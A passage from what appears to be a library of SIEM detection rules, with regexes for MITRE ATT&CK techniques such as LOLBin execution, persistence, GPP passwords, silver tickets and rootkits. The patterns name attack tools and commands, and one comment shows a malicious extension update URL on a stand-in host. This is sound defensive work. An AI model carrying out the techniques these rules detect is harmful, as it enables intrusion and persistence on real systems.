      { field: "message", operator: "regex", value: "(?i)(MSSQL.*linked.*server.*lateral|sp_linkedservers.*exec.*remote|OPENQUERY.*linked.*server.*lateral|MSSQL.*EXEC.*AT.*linked.*server|SQL.*Server.*linked.*lateral.*move)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Lateral Movement",
    alertTitle: "MSSQL Linked Server Lateral Movement",
    mitreTactics: ["TA0008"],
    mitreTechniqueIds: ["T1210"],
  },
  {
    name: "Active Directory Object Attribute Tampering",
    description: "Detects unauthorized modification of sensitive AD object attributes (msDS-AllowedToActOnBehalfOfOtherIdentity).",
    ruleType: "pattern_match",
    conditions: [
      // Was `AD.*attribute.*tamper.*unauth` — a verdict no domain controller
      // emits. Now reads the attributes themselves in a 5136: the RBCD attribute,
      // the shadow-credentials attribute, an SPN or userAccountControl write, and
      // the tools that set them. An ordinary description change stays quiet.
      // msDS-KeyCredentialLink is NOT read on its own: Windows Hello for Business
      // writes it on every passwordless enrolment, which the false-positive bench
      // caught at 200 alerts. It now needs a privileged or computer target — the
      // thing that separates Whisker from an employee registering a PIN.
      // msDS-KeyCredentialLink and the Whisker tooling moved out to the
      // purpose-named shadow-credentials rule; carrying them here meant two
      // criticals for one write. What is left is what only this rule reads: the
      // RBCD attribute, an SPN or userAccountControl write in a 5136, and
      // unconstrained delegation.
      { field: "message", operator: "regex", value: "(?i)(msDS-AllowedToActOnBehalfOfOtherIdentity|PrincipalsAllowedToDelegateToAccount|(^|\\D)5136\\D[^\\n]{0,160}(servicePrincipalName|userAccountControl|scriptPath)|userAccountControl[^\\n]{0,60}TRUSTED_FOR_DELEGATION)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Privilege Escalation",
    alertTitle: "AD Object Attribute Tampering for Privilege Escalation",
    mitreTactics: ["TA0004"],
    mitreTechniqueIds: ["T1484"],
  },

  // ── MITRE ATT&CK Full Coverage - Reconnaissance (TA0043) ─────────────────
  {
    name: "Passive DNS Historical Record Harvesting",
    description: "Detects bulk passive DNS lookups against organization infrastructure for historical mapping.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(passive.*DNS.*historical.*harvest|pDNS.*bulk.*query.*org|historical.*DNS.*record.*recon|RiskIQ.*passive.*DNS.*harvest|DNS.*history.*bulk.*org)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 60,
    outputSeverity: "low",
    outputCategory: "Reconnaissance",
    alertTitle: "Passive DNS Historical Data Harvesting",
    mitreTactics: ["TA0043"],
    mitreTechniqueIds: ["T1596.001"],
  },
  {
    name: "WHOIS Data Mining for Target Organization",
    description: "Detects systematic WHOIS queries targeting an organization's IP ranges and domain portfolio.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(WHOIS.*org.*bulk.*query|whois.*IP.*range.*recon|ARIN.*RIPE.*APNIC.*bulk.*query|IP.*WHOIS.*harvest.*org|WHOIS.*registrar.*org.*data.*mine)" },
    ],
    ruleLogic: { threshold: 10, groupBy: "src_ip" },
    timeWindowMinutes: 60,
    outputSeverity: "low",
    outputCategory: "Reconnaissance",
    alertTitle: "WHOIS Data Mining for Organization Asset Mapping",
    mitreTactics: ["TA0043"],
    mitreTechniqueIds: ["T1596.002"],
  },
  {
    name: "Employee Email Address Harvesting",
    description: "Detects systematic harvesting of employee email addresses from public sources.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(email.*harvest.*corporate.*domain|employee.*email.*scrape.*detect|hunter\\.io.*org.*email|email.*enumeration.*corp.*domain|email.*gather.*corporate.*recon)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 60,
    outputSeverity: "low",
    outputCategory: "Reconnaissance",
    alertTitle: "Corporate Employee Email Address Harvesting",
    mitreTactics: ["TA0043"],
    mitreTechniqueIds: ["T1589.002"],
  },
  {
    name: "Network Topology Discovery via SNMP Walk",
    description: "Detects SNMP walk operations mapping internal network topology.",
    ruleType: "threshold",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(snmpwalk.*network.*topology|SNMP.*OID.*walk.*scan|snmp-check.*network.*map|SNMP.*bulk.*get.*topology|network.*discover.*SNMP.*walk)" },
    ],
    ruleLogic: { threshold: 5, groupBy: "src_ip", uniqueField: "dst_ip" },
    timeWindowMinutes: 10,
    outputSeverity: "medium",
    outputCategory: "Reconnaissance",
    alertTitle: "SNMP Walk Network Topology Discovery",
    mitreTactics: ["TA0043"],
    mitreTechniqueIds: ["T1595.001"],
  },
  {
    name: "Application Fingerprinting via HTTP Headers",
    description: "Detects systematic application version fingerprinting via HTTP response header analysis.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(HTTP.*header.*fingerprint.*app|server.*banner.*grab.*detect|X-Powered-By.*enumerate|application.*version.*fingerprint|WhatWeb.*fingerprint.*detect)" },
    ],
    ruleLogic: { threshold: 5, groupBy: "src_ip" },
    timeWindowMinutes: 5,
    outputSeverity: "low",
    outputCategory: "Reconnaissance",
    alertTitle: "HTTP Application Fingerprinting Activity",
    mitreTactics: ["TA0043"],
    mitreTechniqueIds: ["T1595.002"],
  },

  // ── MITRE ATT&CK Full Coverage - Resource Development (TA0042) ───────────
  {
    name: "Attacker Infrastructure Hosting on Cloud Provider",
    description: "Detects connections to newly provisioned cloud resources being used as attacker infrastructure.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(attacker.*infra.*cloud.*new|malicious.*VPS.*cloud.*detect|threat.*actor.*AWS.*EC2.*abuse|attacker.*Azure.*VM.*infrastructure|malicious.*cloud.*resource.*detect)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Command and Control",
    alertTitle: "Attacker Cloud Infrastructure Connection",
    mitreTactics: ["TA0042"],
    mitreTechniqueIds: ["T1583.006"],
  },
  {
    name: "Compromised Website Used as Watering Hole",
    description: "Detects corporate users visiting websites known to be compromised as watering holes.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(watering.*hole.*site.*visit|compromised.*website.*drive-by|malicious.*iframe.*inject.*site|strategic.*web.*compromise.*visit|SWC.*watering.*hole.*detect)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Initial Access",
    alertTitle: "Watering Hole Compromised Website Visited",
    mitreTactics: ["TA0042"],
    mitreTechniqueIds: ["T1584.004"],
  },

  // ── MITRE ATT&CK - Execution Techniques (TA0002) Extended ────────────────
  {
    name: "Inter-Process Communication Abuse",
    description: "Detects abuse of IPC mechanisms (pipes, shared memory, message queues) for malicious execution.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(IPC.*abuse.*malicious|shared.*memory.*inject|message.*queue.*exploit|interprocess.*comm.*abuse|IPC.*channel.*malware)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Execution",
    alertTitle: "Inter-Process Communication Mechanism Abuse",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1559"],
  },
  {
    name: "Exploitation via Third-Party Software Component",
    description: "Detects exploitation of vulnerabilities in third-party software components (Struts, Log4j style).",
    ruleType: "pattern_match",
    conditions: [
      // Was `third.*party.*component.*exploit`. Now reads the ecosystem plus a
      // CVE or an exploit verb, a dependency described as actively exploited, and
      // the named supply-chain incidents (xz-utils, polyfill.io, event-stream,
      // ua-parser-js, node-ipc, colors.js). log4j and Struts are deliberately
      // absent — their own rules own them, and duplicating here would put two
      // criticals on one request.
      { field: "message", operator: "regex", value: "(?i)((npm|pypi|maven|nuget|rubygems|packagist|crates\\.io)[^\\n]{0,60}(CVE-\\d{4}-\\d{4,7}|exploit|malicious)|(dependency|transitive|third[\\s_-]?party|vendored)[^\\n]{0,40}(librar|component|package|module)[^\\n]{0,60}(exploit|\\bRCE\\b|actively[\\s_-]?exploit)|(xz-utils|liblzma|polyfill\\.io|event-stream|ua-parser-js|node-ipc|colors\\.js)[^\\n]{0,60}(exploit|backdoor|malicious|compromis))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Execution",
    alertTitle: "Third-Party Software Component Exploitation",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1203"],
  },
  {
    name: "Hypertext Application (HTA) File Execution",
    description: "Detects execution of HTA files which can bypass application controls.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(mshta.*\\.hta.*exec|HTA.*file.*execute|HTML.*application.*mshta.*run|\\.hta.*VBScript.*exec|mshta.*remote.*url.*exec|\\\\mshta\\.exe[^\\n]{0,400}cmd=[^\\n]{0,200}(?:https?://|\\.hta\\b|vbscript:|javascript:))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Execution",
    alertTitle: "HTA (HTML Application) File Executed",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1218.005"],
  },
  {
    name: "Windows Script Host JScript Execution",
    description: "Detects malicious JScript execution via Windows Script Host (cscript/wscript).",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(wscript.*\\.js.*exec|cscript.*JScript.*run|\\.js.*WSH.*execute|JScript.*wscript.*suspicious|WSH.*jscript.*malware|\\\\[wc]script\\.exe[^\\n]{0,400}cmd=[^\\n]{0,300}(?:\\.jse?\\b|//e:jscript))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Execution",
    alertTitle: "Malicious JScript Execution via Windows Script Host",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1059.007"],
  },
  {
    name: "InstallUtil LOLBin Execution",
    description: "Detects use of InstallUtil.exe for bypassing application whitelisting.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(InstallUtil.*\\.exe.*execute|InstallUtil.*LOLBin|InstallUtil.*bypass.*applocker|installutil.*logfile.*malicious|Microsoft\\.NET.*InstallUtil.*uninstall|\\\\installutil\\.exe[^\\n]{0,400}cmd=[^\\n]{0,200}(?:/u\\b|/logfile=|/logtoconsole=false))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "InstallUtil.exe LOLBin Application Control Bypass",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1218.004"],
  },
  {
    name: "Regasm/Regsvcs LOLBin Execution",
    description: "Detects use of Regasm.exe or Regsvcs.exe for application control bypass.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(regasm\\.exe.*malicious.*exec|regsvcs.*LOLBin.*run|regasm.*bypass.*applocker|Regsvcs.*bypass.*whitelist|regasm.*dll.*register.*exploit|\\\\reg(?:asm|svcs)\\.exe[^\\n]{0,400}cmd=[^\\n]{0,300}\\\\(?:users|programdata|temp|windows\\\\temp)\\\\)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Regasm/Regsvcs LOLBin Application Control Bypass",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1218.009"],
  },
  {
    name: "Odbcconf LOLBin for DLL Loading",
    description: "Detects use of Odbcconf.exe to load malicious DLLs bypassing application controls.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(odbcconf.*\\.dll.*load|odbcconf.*LOLBin.*DLL|odbcconf.*REGSVR.*malicious|odbcconf.*bypass.*applocker|odbcconf\\.exe.*suspicious|\\\\odbcconf\\.exe[^\\n]{0,400}cmd=[^\\n]{0,200}(?:regsvr|[-/]f\\b|\\.rsp\\b))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Odbcconf.exe LOLBin DLL Loading",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1218.008"],
  },

  // ── MITRE ATT&CK - Persistence Extended (TA0003) ──────────────────────────
  {
    name: "Systemd Service Persistence on Linux",
    description: "Detects creation of malicious systemd service units for persistence.",
    ruleType: "pattern_match",
    conditions: [
      // Needed "new", "suspicious", "malicious" or the literal word "persistence".
      // auditd reports the real thing as
      //   type=SYSCALL … name="/etc/systemd/system/backdoor.service"
      // so neither this rule nor its sibling ("Systemd Service Unit File Backdoor",
      // which needs "malicious"/"backdoor"/"malware") fired on a unit file being
      // written. The prose forms are kept for products that pre-label the finding.
      { field: "message", operator: "regex", value: "(?i)((?:/etc|/run|/usr/lib|/lib)/systemd/system[^\\n]{0,80}\\.(?:\\bservice|\\btimer|\\bsocket|\\bpath)|systemctl[^\\n]{0,60}(?:\\benable|\\blink|--now)|/etc/systemd/system[^\\n]{0,100}new[^\\n]{0,100}service|systemd[^\\n]{0,100}service[^\\n]{0,100}persistence)" },
      // A PACKAGE MANAGER IS NOT THE ATTACKER. The auditd parser puts the whole record
      // in the message, so `exe="/usr/bin/dpkg"` is readable here — and without this,
      // every package that ships a systemd unit raised a HIGH titled "Malicious Systemd
      // Service Unit Created". Measured: `dpkg` creating
      // `/etc/systemd/system/node_exporter.service` fired it, which means an ordinary
      // `apt upgrade` produces a burst of them. Writing a unit by hand with `tee`, or
      // enabling one with `systemctl`, still fires — those are the records this rule is
      // for, and they are what the gate asserts.
      { field: "message", operator: "not_regex", value: "(?i)(?:exe|comm)=\"?[^\"\\n]{0,24}\\b(?:dpkg|apt|apt-get|rpm|yum|dnf|zypper|pacman|snapd|puppet|chef-client|salt-minion|cloud-init)\\b" },
      { field: "message", operator: "regex", value: "(?i)(syscall=(?:82|87|263|316|257)|\\btee\\b|\\bsed\\s|>>|\\btruncat|\\bchmod|\\bchown|\\bcreat|\\brename|\\bwrite\\b|\\bsystemctl|daemon-reload|\\benable)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Persistence",
    alertTitle: "Malicious Systemd Service Unit Created",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1543.002"],
  },
  {
    name: "Windows Startup Folder Persistence",
    description: "Detects files dropped in Windows Startup folders for persistence.",
    ruleType: "pattern_match",
    conditions: [
      // Absorbs `Startup Folder Backdoor Placed` and `Startup Folder
      // Persistence Item Added` -- three rules, one technique, one threshold,
      // and the same prose chain written out three times. Raised from medium to
      // high on merge, where the other two already were. Only the FORWARD
      // direction is read, and the [^\n.\\] run forces the match to be the file
      // dropped INTO the Startup folder. A first draft also read the reverse
      // direction, extension-then-path, for log shapes that name the file first
      // -- and it fired on Teams.lnk and on notes.txt, because a Sysmon
      // FileCreate names the WRITING process first: `Image: ...\Update.exe
      // TargetFilename: ...\Startup\Teams.lnk` puts an .exe within 90
      // characters of the Startup path on every record, benign or not. .lnk and
      // .url are absent for a separate reason: a shortcut in Startup is how
      // Teams, OneDrive and half the corporate estate persist.
      { field: "message", operator: "regex", value: "(?i)(Start[\\s_]?Menu\\\\Programs\\\\Startup\\\\[^\\n.\\\\]{0,60}\\.(?:exe|dll|scr|bat|cmd|ps1|psm1|vbs|vbe|js|jse|wsf|wsh|hta|pif|jar|com)\\b|shell:startup\\\\?[^\\n.\\\\]{0,50}\\.(?:exe|dll|scr|bat|cmd|ps1|vbs|js|hta|pif)\\b)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Persistence",
    alertTitle: "File Dropped in Windows Startup Folder",
    mitreTactics: ["TA0003"],
    mitreTechniqueIds: ["T1547.001"],
  },
  // WITHDRAWN: "Browser Extension Persistence Installation". Five prose chains
  // needing the log to name the product AND the mechanism AND the intent —
  // `browser.*extension.*forced.*install.*persist`,
  // `Chrome.*extension.*force.*install.*GPO`,
  // `browser.*plugin.*policy.*install.*malicious`. What Windows writes is a
  // registry value:
  //
  //   TargetObject: HKLM\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist\1
  //   Details: abcdefghijklmnopabcdefghijklmnop;https://evil.example/updates.xml
  //
  // Measured: that line and the `Extensions\<id>\update_url` side-load key both
  // raised NOTHING anywhere in the library, this rule included. Its claim is
  // the forcelist, and it could not read one.
  //
  // `Malicious Browser Extension Installed` owns the technique now and reads
  // both registry forms — with the update URL compared against the browser
  // vendor's own CRX host rather than a list of suspicious TLDs, so an attacker
  // on a `.com` is no longer invisible.

  // ── MITRE ATT&CK - Privilege Escalation Extended (TA0004) ─────────────────
  {
    name: "Sudo Token Reuse After Expiry",
    description: "Detects reuse of sudo authentication tokens without re-authentication.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(sudo.*token.*reuse|sudo.*timestamp.*reuse.*exploit|sudo.*bypass.*tty.*ticket|sudo.*auth.*token.*abuse|sudo.*without.*password.*exploit)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Privilege Escalation",
    alertTitle: "Sudo Token Reuse Privilege Escalation",
    mitreTactics: ["TA0004"],
    mitreTechniqueIds: ["T1548.003"],
  },
  {
    name: "Group Policy Preferences Password Exposure",
    description: "Detects access to GPP files containing reversibly encrypted passwords.",
    ruleType: "pattern_match",
    conditions: [
      // REWRITTEN ONTO WHAT THE RECORD SAYS. The attack is READING Groups.xml out of SYSVOL, where a GPP cPassword is encrypted with a key Microsoft published. The rule wanted `GPP password cPassword` adjacent; the record is a Get-Content of the UNC path.
      // DET-19: reading SYSVOL Groups.xml is ordinary Group Policy processing; the exposure is the
      // cpassword attribute in it. The bare read branches were removed — cPassword, Get-GPPPassword and
      // gpp-decrypt are what show the password being sought or found.
      { field: "message", operator: "regex", value: "(?i)(cPassword|Get-GPPPassword|gpp-?decrypt)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Credential Access",
    alertTitle: "Group Policy Preferences Password Exposure",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1552.006"],
  },
  {
    name: "Unquoted Service Path Exploitation",
    description: "Detects exploitation of Windows services with unquoted paths for privilege escalation.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(unquoted.*service.*path.*exploit|service.*path.*space.*privesc|unquoted.*path.*malicious.*binary|service.*install.*unquoted.*path|service.*binary.*path.*space.*inject)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Privilege Escalation",
    alertTitle: "Unquoted Service Path Privilege Escalation",
    mitreTactics: ["TA0004"],
    mitreTechniqueIds: ["T1574.009"],
  },

  // ── MITRE ATT&CK - Defense Evasion Extended (TA0005) ─────────────────────
  {
    name: "Binary Padding for Hash Evasion",
    description: "Detects binary padding techniques used to alter file hashes to evade AV detection.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(binary.*padding.*hash.*evade|file.*pad.*null.*byte.*AV|binary.*append.*junk.*hash.*change|file.*hash.*obfuscate.*pad|PE.*file.*pad.*AV.*bypass)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Defense Evasion",
    alertTitle: "Binary Padding Hash Evasion Technique",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1027.001"],
  },
  {
    name: "Software Packing Detected",
    description: "Detects packed executables that use compression to evade static analysis.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(UPX.*packed.*binary|PE.*packer.*detected|executable.*packed.*AV.*evade|custom.*packer.*detect|binary.*obfuscated.*packer|cmd=[^\\n]{0,120}\\bupx\\b[^\\n]{0,8} -{1,2}(?:\\d|best|brute|ultra-brute|o\\b|f\\b))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Defense Evasion",
    alertTitle: "Packed Executable Detected",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1027.002"],
  },
  {
    name: "Indicator Blocking via Null Route",
    description: "Detects null routing of TI feed IP ranges to prevent threat intelligence updates.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(null.*route.*TI.*feed|blackhole.*threat.*intel.*update|route.*block.*AV.*update|DNS.*block.*security.*vendor|route.*null.*security.*update)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Threat Intelligence Feed Null Routed",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1562.003"],
  },
  {
    name: "Compile After Delivery - Source Code Execution",
    description: "Detects delivery of source code that is compiled on the target to evade AV detection.",
    ruleType: "pattern_match",
    conditions: [
      // REWRITTEN ONTO WHAT THE RECORD SAYS. Sysmon names the compiler, the source file and the path it came from. Nothing writes 'compile after delivery'.
      // DET-17: `csc.exe ... hello.cs` is a developer compiling. Compilation now counts when the source
      // sits in a user-writable drop path or a script host / Office process started the compiler.
      { field: "message", operator: "regex", value: "(?i)((?:csc|vbc|jsc)\\.exe[^\\n]{0,160}(?:\\\\Users\\\\Public\\\\|\\\\AppData\\\\|\\\\Temp\\\\|\\\\Downloads\\\\|\\\\ProgramData\\\\|/tmp/|/dev/shm/)[^\\n]{0,80}\\.(?:cs|vb|js)\\b|(?:csc|vbc)\\.exe[^\\n]{0,90}(?:AppData|\\\\Temp\\\\|\\\\Public\\\\|/tmp/)|(?:csc|vbc|jsc)\\.exe[^\\n]{0,240}ParentImage[\\s:=]{1,3}[^\\n]{0,80}(?:powershell|pwsh|wscript|cscript|mshta|winword|excel|outlook|rundll32|regsvr32)\\.exe|\\bgcc\\b[^\\n]{0,60}(?:/tmp/|/dev/shm/)[^\\n]{0,40}\\.c\\b|compile[^\\n]{0,30}after[^\\n]{0,30}delivery)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Defense Evasion",
    alertTitle: "Compile After Delivery - Source Code Compiled on Target",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1027.004"],
  },
  {
    name: "Rootkit - System Call Hooking",
    description: "Detects system call hooking by rootkits to hide processes or files.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. "syscall.*hook.*rootkit" waits for a product to
      // announce a rootkit. The kernel itself is far more forthcoming: the symbol a
      // hooking module resolves (sys_call_table, kallsyms_lookup_name), the ftrace
      // or kprobe registration on a syscall entry point, and the taint flag the
      // kernel prints when an out-of-tree or unsigned module is loaded.
      { field: "message", operator: "regex", value: "(?i)(sys_call_table|kallsyms_lookup_name[^\\n]{0,60}(sys_|__x64_sys_)|register_kprobe[^\\n]{0,60}(sys_|__x64_sys_)|ftrace[^\\n]{0,40}hook[^\\n]{0,40}(sys_|syscall)|\\bSSDT\\b[^\\n]{0,40}(hook|modif|patch|tamper)|\\bIDT\\b[^\\n]{0,30}(hook|patch)|inline[\\s_-]?hook[^\\n]{0,30}(syscall|sys_|Nt[A-Z])|module[^\\n]{0,40}(taint|unsigned|out-of-tree)[^\\n]{0,60}(load|insmod)|loading out-of-tree module)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Defense Evasion",
    alertTitle: "Rootkit System Call Hooking Detected",
    mitreTactics: ["TA0005"],
    mitreTechniqueIds: ["T1014"],
  },

  // ── MITRE ATT&CK - Credential Access Extended (TA0006) ───────────────────
  {
    name: "Network Device Credential Theft via SNMP",
    description: "Detects credential theft from network devices via misconfigured SNMP.",
    ruleType: "pattern_match",
    conditions: [
      // REWRITTEN ONTO WHAT THE RECORD SAYS. Cisco states the community string and the OID. A
      // NETWORK-MANAGEMENT STATION LEGITIMATELY BACKS UP running-config OVER SNMP, so
      // pulling the config is not by itself the finding: an UNAUTHENTICATED attempt at it,
      // or one using a default community string, is. Brute-force rules fired on the auth
      // failure; none of them read the config pull that came with it.
      { field: "message", operator: "regex", value: "(?i)(SNMP-[0-9]-AUTHFAIL[^\\n]{0,140}(?:running-config|1\\.3\\.6\\.1\\.4\\.1\\.9\\.9\\.43|snmpwalk)|community[\\s:=\\\"]{1,4}[\\\"']?(?:private|public)\\b[^\\n]{0,100}(?:running-config|config[\\s_]copy|tftp)|1\\.3\\.6\\.1\\.4\\.1\\.9\\.9\\.96[^\\n]{0,60}(?:tftp|copy|write)|snmp[^\\n]{0,60}(?:unauthori[sz]|authFail|authentication[\\s_]failure)[^\\n]{0,80}config|snmp[^\\n]{0,40}write[^\\n]{0,20}community[^\\n]{0,20}default)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Credential Access",
    alertTitle: "Network Device Credential Exposure via SNMP",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1552"],
  },
  {
    name: "Silver Ticket Attack Detected",
    description: "Detects Silver Ticket attacks forging service tickets without TGT.",
    ruleType: "pattern_match",
    conditions: [
      // Survivor of FOUR silver-ticket rules. It also absorbs the one that had
      // `4769 … 0x(17|1f)` in it — which is not a silver ticket at all, it is an
      // RC4 service ticket, i.e. ordinary kerberoasting and ordinary legacy
      // traffic. That single branch is why one kerberoasting request raised a
      // CRITICAL alert with the wrong attack name on it.
      //
      // A silver ticket's real signature is a TGS presented with no preceding
      // TGT, which needs correlation state a pattern cannot hold. So this rule
      // claims only what a single line can actually prove: explicit forgery, the
      // mimikatz invocation that carries /service (that IS the silver variant),
      // and a device that has already reached the conclusion itself.
      { field: "message", operator: "regex", value: "(?i)(silver.?ticket|forged[^\\n]{0,20}(service[^\\n]{0,4})?ticket|kerberos[^\\n]{0,20}service[^\\n]{0,10}ticket[^\\n]{0,10}forg|TGS[^\\n]{0,24}without[^\\n]{0,24}TGT|kerberos::golden[^\\n]{0,60}/service[:=]|mimikatz[^\\n]{0,24}kerberos[^\\n]{0,20}silver|NTLM[^\\n]{0,20}hash[^\\n]{0,20}silver)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Credential Access",
    alertTitle: "Silver Ticket Attack - Forged Kerberos Service Ticket",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1558.002"],
  },

  // ── MITRE ATT&CK - Discovery Extended (TA0007) ────────────────────────────
  {
    name: "System Information Discovery via Systeminfo",
    description: "Detects systematic use of system information commands for target profiling.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(systeminfo.*exec.*post-exploit|system.*info.*gather.*profil|systeminfo\\.exe.*lateral.*host|wmic.*computersystem.*get.*recon|systeminfo.*gather.*target|cmd=[^\\n]{0,40}\\bwmic\\b[^\\n]{0,60}\\bcomputersystem\\b +get\\b|cmd=systeminfo\\b)" },
    ],
    ruleLogic: { threshold: 5, groupBy: "user", uniqueField: "host" },
    timeWindowMinutes: 30,
    outputSeverity: "medium",
    outputCategory: "Discovery",
    alertTitle: "System Information Discovery - Post-Compromise Profiling",
    mitreTactics: ["TA0007"],
    mitreTechniqueIds: ["T1082"],
  },
  {
    name: "Security Software Discovery",
    description: "Detects enumeration of installed security software to plan evasion.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(AV.*software.*enumerate.*post|security.*product.*list.*detect|wmic.*AntiVirusProduct.*get|sc.*query.*security.*software|Get-MpComputerStatus.*recon)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "medium",
    outputCategory: "Discovery",
    alertTitle: "Security Software Discovery for Evasion Planning",
    mitreTactics: ["TA0007"],
    mitreTechniqueIds: ["T1518.001"],
  },
  {
    name: "Cloud Infrastructure Discovery",
    description: "Detects enumeration of cloud services, regions, and resources after initial compromise.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(aws.*ec2.*describe.*all.*post-compromise|az.*resource.*list.*all.*enum|gcloud.*projects.*list.*recon|cloud.*service.*enumerate.*post|aws.*iam.*list.*users.*recon)" },
    ],
    ruleLogic: { threshold: 5, groupBy: "user" },
    timeWindowMinutes: 10,
    outputSeverity: "high",
    outputCategory: "Discovery",
    alertTitle: "Cloud Infrastructure Discovery Post-Compromise",
    mitreTactics: ["TA0007"],
    mitreTechniqueIds: ["T1580"],
  },
  {
    name: "Password Policy Discovery",
    description: "Detects enumeration of domain password policies to tune attack parameters.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(\\bnet\\b[^\\n]{0,20}\\baccounts\\b[^\\n]{0,60}\\bdomain\\b[^\\n]{0,60}\\bpolicy\\b[^\\n]{0,60}\\benum|Get-ADDefaultDomainPasswordPolicy|\\bpassword\\b[^\\n]{0,40}\\bpolicy\\b[^\\n]{0,60}\\bdiscover[^\\n]{0,60}\\bAD\\b|\\bdomain\\b[^\\n]{0,40}\\blockout\\b[^\\n]{0,40}\\bthreshold\\b[^\\n]{0,60}\\benum|\\bpassword\\b[^\\n]{0,40}\\bcomplexity\\b[^\\n]{0,60}\\bdiscover|cmd=[^\\n]{0,80}\\bnet1? +accounts\\b|\\bnet1?\\.exe\\\"? +accounts\\b)" },
